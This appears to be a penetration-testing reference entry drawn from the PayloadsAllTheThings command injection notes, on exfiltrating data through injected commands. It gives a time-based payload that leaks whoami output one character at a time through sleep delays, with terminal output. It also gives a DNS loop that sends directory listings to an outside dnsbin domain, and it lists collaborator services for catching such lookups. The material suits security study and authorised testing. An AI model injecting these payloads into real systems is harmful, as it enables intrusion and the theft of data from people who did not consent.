---
id: patt-command-injection-data-exfiltration
name: Command Injection — Data Exfiltration
description: Extracting data char by char and detect the correct value based on the delay.
tags: [web, payloadsallthethings, cmdi, rce, os-command-injection, command-execution]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Command Injection/README.md
---

## Data Exfiltration

### Time Based Data Exfiltration

Extracting data char by char and detect the correct value based on the delay.

* Correct value: wait 5 seconds

  ```powershell
  swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
  real    0m5.007s
  user    0m0.000s
  sys 0m0.000s
  ```

* Incorrect value: no delay

  ```powershell
  swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi
  real    0m0.002s
  user    0m0.000s
  sys 0m0.000s
  ```

### Dns Based Data Exfiltration

Based on the tool from [HoLyVieR/dnsbin](https://github.com/HoLyVieR/dnsbin), also hosted at [dnsbin.zhack.ca](http://dnsbin.zhack.ca/)

1. Go to [dnsbin.zhack.ca](http://dnsbin.zhack.ca)
2. Execute a simple 'ls'

  ```powershell
  for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done
  ```

Online tools to check for DNS based data exfiltration:

* [dnsbin.zhack.ca](http://dnsbin.zhack.ca)
* [app.interactsh.com](https://app.interactsh.com)
* [portswigger.net](https://portswigger.net/burp/documentation/collaborator)
